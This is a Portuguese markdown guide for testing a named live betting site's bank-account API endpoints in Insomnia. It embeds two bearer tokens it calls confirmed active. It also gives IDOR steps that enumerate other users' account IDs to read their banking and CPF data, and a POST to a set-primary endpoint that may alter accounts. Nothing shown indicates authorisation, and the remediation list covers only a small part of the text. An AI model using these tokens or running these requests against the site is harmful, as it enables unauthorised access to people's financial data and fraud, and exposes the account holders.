# 🔴 TESTE CRÍTICO: /users/bank-accounts

Este é um dos endpoints **MAIS CRÍTICOS** encontrados, pois pode expor dados bancários sensíveis.

## ⚠️ Por que é Crítico?

- **Dados bancários** são informações extremamente sensíveis
- Violação de **LGPD** (Lei Geral de Proteção de Dados)
- Pode expor: contas, agências, CPF, dados pessoais
- Risco de **fraude financeira**

## 📋 Endpoints Relacionados Encontrados

```
https://jonbet.bet.br/users/bank-accounts
https://jonbet.bet.br/users/bank-accounts/
https://jonbet.bet.br/users/bank-accounts/set-primary/
https://jonbet.bet.br/users/bank-accounts?sorted=true&userData=true
```

## 🧪 Como Testar no Insomnia

### Teste 1: SEM Autenticação (Verificar Proteção)

**Método:** GET  
**URL:** `https://jonbet.bet.br/users/bank-accounts`

**Headers:**
```
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
```

**Resultado Esperado:**
- ✅ **401/403** = Endpoint protegido (bom)
- 🔴 **200** = VULNERABILIDADE CRÍTICA (endpoint exposto!)

---

### Teste 2: COM Token 1 (Token ATIVO confirmado)

**Método:** GET  
**URL:** `https://jonbet.bet.br/users/bank-accounts`

**Headers:**
```
Authorization: Bearer 33363295-f3f3-49aa-8d76-4308c16fd492
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
Accept: application/json
```

**O que verificar:**
- Se retornar dados bancários = 🔴 **VULNERABILIDADE CRÍTICA**
- Verificar se o token realmente pertence a um usuário válido
- Verificar se retorna dados de outros usuários (IDOR)

---

### Teste 3: COM Token 2 (Token ATIVO confirmado)

**Método:** GET  
**URL:** `https://jonbet.bet.br/users/bank-accounts`

**Headers:**
```
Authorization: Bearer 277fae81-c12a-4d80-9ff1-2b091774f582
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
```

---

### Teste 4: COM Parâmetros (Pode expor mais dados)

**Método:** GET  
**URL:** `https://jonbet.bet.br/users/bank-accounts?sorted=true&userData=true`

**Headers:**
```
Authorization: Bearer 33363295-f3f3-49aa-8d76-4308c16fd492
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36
```

**Nota:** O parâmetro `userData=true` pode expor informações adicionais do usuário.

---

### Teste 5: Endpoint set-primary (Modificar Conta)

**Método:** POST/PUT  
**URL:** `https://jonbet.bet.br/users/bank-accounts/set-primary/`

**Headers:**
```
Authorization: Bearer 33363295-f3f3-49aa-8d76-4308c16fd492
Content-Type: application/json
```

**Body (JSON):**
```json
{
  "account_id": 1
}
```

**⚠️ CUIDADO:** Este endpoint pode permitir modificar contas bancárias!

---

## 🔍 Dados Sensíveis que Podem Ser Expostos

### Informações Bancárias:
- ✅ Número da conta
- ✅ Agência
- ✅ CPF/CNPJ do titular
- ✅ Nome do banco
- ✅ Tipo de conta (poupança/corrente)
- ✅ Nome completo do titular
- ✅ Status da conta (ativa/inativa)
- ✅ Data de cadastro
- ✅ Conta primária/secundária

### Exemplo de Resposta Vulnerável:
```json
{
  "bank_accounts": [
    {
      "id": 123,
      "bank_name": "Banco do Brasil",
      "bank_code": "001",
      "agency": "1234",
      "account": "12345-6",
      "account_type": "corrente",
      "cpf": "123.456.789-00",
      "account_holder": "João Silva",
      "is_primary": true,
      "created_at": "2024-01-01T00:00:00Z"
    },
    {
      "id": 124,
      "bank_name": "Itaú",
      "agency": "5678",
      "account": "98765-4",
      "cpf": "987.654.321-00",
      "account_holder": "Maria Santos"
    }
  ]
}
```

---

## 🎯 Testes de IDOR (Insecure Direct Object Reference)

Tente acessar contas bancárias de outros usuários:

```
GET https://jonbet.bet.br/users/bank-accounts/1
GET https://jonbet.bet.br/users/bank-accounts/2
GET https://jonbet.bet.br/users/bank-accounts/999
```

**Com Token:**
```
Authorization: Bearer 33363295-f3f3-49aa-8d76-4308c16fd492
```

**Se conseguir acessar contas de outros usuários = 🔴 VULNERABILIDADE CRÍTICA**

---

## 📊 Status Codes e Significados

| Status | Significado | Severidade |
|--------|-------------|------------|
| **200** | Endpoint acessível com dados | 🔴 **CRÍTICO** |
| **401** | Requer autenticação | ✅ Protegido |
| **403** | Acesso negado | ✅ Protegido |
| **404** | Endpoint não existe | ℹ️ Normal |
| **500** | Erro do servidor | 🟡 Possível vulnerabilidade |

---

## ⚠️ Níveis de Vulnerabilidade

### 🔴 CRÍTICO - Endpoint Exposto Sem Autenticação
- Qualquer pessoa pode ver contas bancárias
- Violação grave de privacidade
- Risco de fraude

### 🟠 ALTO - Token Válido mas Sem Validação de Usuário
- Tokens podem ser reutilizados
- Falta de validação adequada
- Possível acesso a dados de outros usuários

### 🟡 MÉDIO - Exposição de Informações em Erros
- Mensagens de erro revelam estrutura
- Stack traces expõem código
- Informações úteis para atacantes

---

## 🛡️ Recomendações de Segurança

Se este endpoint estiver vulnerável:

1. ✅ **Implementar autenticação obrigatória**
2. ✅ **Validar se o token pertence ao usuário**
3. ✅ **Implementar rate limiting** (limitar requisições)
4. ✅ **Logar todos os acessos** (auditoria)
5. ✅ **Criptografar dados sensíveis** no banco
6. ✅ **Implementar validação de IDOR** (não permitir acesso a dados de outros usuários)
7. ✅ **Implementar 2FA** para operações sensíveis
8. ✅ **Notificar usuário** de acessos a dados bancários

---

## 📝 Passo a Passo no Insomnia

1. **Criar Nova Requisição:**
   - Nome: "Bank Accounts - Teste Crítico"
   - Método: **GET**

2. **URL:**
   ```
   https://jonbet.bet.br/users/bank-accounts
   ```

3. **Headers:**
   - `Authorization`: `Bearer 33363295-f3f3-49aa-8d76-4308c16fd492`
   - `User-Agent`: `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36`
   - `Accept`: `application/json`

4. **Query (opcional):**
   - `sorted`: `true`
   - `userData`: `true`

5. **Enviar e Analisar:**
   - Verificar status code
   - Verificar se retorna dados bancários
   - Verificar se dados são sensíveis
   - Documentar resultado

---

## 🎯 Resultado Esperado

Com base nos testes anteriores:
- ✅ Endpoint provavelmente retorna **200**
- ⚠️ Pode estar retornando dados sem validação adequada
- 🔴 **CRÍTICO** se retornar dados bancários reais

**IMPORTANTE:** Documente tudo! Tire prints, salve as respostas, anote os status codes.

